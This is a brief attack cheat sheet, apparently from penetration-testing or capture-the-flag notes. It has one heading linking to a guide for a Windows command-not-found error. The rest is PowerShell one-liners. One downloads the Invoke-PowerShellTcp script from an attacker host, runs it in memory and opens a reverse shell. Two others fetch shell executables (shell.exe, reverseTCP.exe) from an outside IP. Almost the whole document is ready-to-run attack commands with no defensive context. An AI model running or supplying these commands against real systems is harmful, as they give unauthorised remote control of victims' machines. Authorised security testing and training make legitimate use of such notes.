### Fix "not recognized as an external command"
https://helpdeskgeek.com/how-to/fix-not-recognized-as-an-internal-or-external-command/

### Download payload and trigger the reverse shell
```
powershell iex (New-Object Net.WebClient).DownloadString('http://ip:port/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress ip -Port port
```


### Download payload only
* `powershell -c "Invoke-WebRequest -Uri 'ip/shell.exe' -OutFile 'C:\Windows\Temp\shell.exe'"`
* `powershell "(New-Object System.Net.WebClient).Downloadfile('http://10.4.3.98:8000/reverseTCP.exe','reverseTCP.exe')"`

